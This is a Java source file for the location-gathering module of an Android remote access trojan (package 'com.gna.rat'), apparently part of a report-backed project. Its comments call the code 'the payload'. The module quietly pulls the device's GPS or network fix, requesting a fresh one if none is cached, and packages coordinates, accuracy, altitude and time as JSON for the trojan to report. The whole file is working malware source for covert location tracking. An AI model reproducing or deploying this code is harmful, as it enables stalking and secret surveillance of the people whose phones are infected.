package com.gna.rat;

import android.content.Context;
import android.location.Location;
import android.location.LocationManager;

import org.json.JSONObject;

/**
 * Location module (report Table 3.3, get_location).
 *
 * Uses the platform LocationManager rather than Google's fused provider so
 * the payload carries no Play Services dependency. It reads the last known
 * fix from the GPS and network providers; if neither has a fix, it asks for
 * a single current update with a short timeout.
 */
public final class LocationModule {

    private LocationModule() {
    }

    public static JSONObject getLocation(Context ctx) {
        JSONObject out = new JSONObject();
        try {
            LocationManager lm = (LocationManager) ctx.getSystemService(
                    Context.LOCATION_SERVICE);
            if (lm == null) {
                Json.put(out, "error", "no location service");
                return out;
            }

            Location best = null;
            String provider = "unknown";
            try {
                Location gps = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                if (gps != null) {
                    best = gps;
                    provider = LocationManager.GPS_PROVIDER;
                }
                Location net = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                if (net != null && (best == null || net.getTime() > best.getTime())) {
                    best = net;
                    provider = LocationManager.NETWORK_PROVIDER;
                }
            } catch (SecurityException se) {
                Json.put(out, "error", "location permission denied");
                return out;
            }

            if (best == null) {
                best = requestSingleUpdate(lm);
                if (best != null) {
                    provider = "current";
                }
            }

            if (best == null) {
                Json.put(out, "error", "no location fix available");
                return out;
            }

            Json.put(out, "lat", best.getLatitude());
            Json.put(out, "lon", best.getLongitude());
            Json.put(out, "accuracy_m", best.getAccuracy());
            Json.put(out, "altitude_m", best.getAltitude());
            Json.put(out, "provider", provider);
            Json.put(out, "time", best.getTime());
            Json.put(out, "fix", best.hasAccuracy() ? "last known" : "coarse");
        } catch (Throwable t) {
            Json.put(out, "error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    /**
     * Ask for one fresh fix. Android requires a Looper for the listener
     * callback, so this runs on a worker thread with a prepare() call.
     */
    private static Location requestSingleUpdate(LocationManager lm) {
        final Object lock = new Object();
        final Location[] holder = new Location[1];
        final boolean[] done = new boolean[1];

        try {
            android.os.Looper.prepare();
            android.location.LocationListener listener =
                    new android.location.LocationListener() {
                        @Override
                        public void onLocationChanged(Location location) {
                            holder[0] = location;
                            synchronized (lock) {
                                done[0] = true;
                                lock.notifyAll();
                            }
                        }

                        @Override
                        public void onStatusChanged(String p, int s, android.os.Bundle b) {
                        }

                        @Override
                        public void onProviderEnabled(String p) {
                        }

                        @Override
                        public void onProviderDisabled(String p) {
                        }
                    };

            lm.requestSingleUpdate(LocationManager.NETWORK_PROVIDER, listener, null);

            synchronized (lock) {
                long deadline = System.currentTimeMillis() + 8000;
                while (!done[0] && System.currentTimeMillis() < deadline) {
                    lock.wait(500);
                }
            }
            lm.removeUpdates(listener);
        } catch (Throwable t) {
            return null;
        }
        return holder[0];
    }
}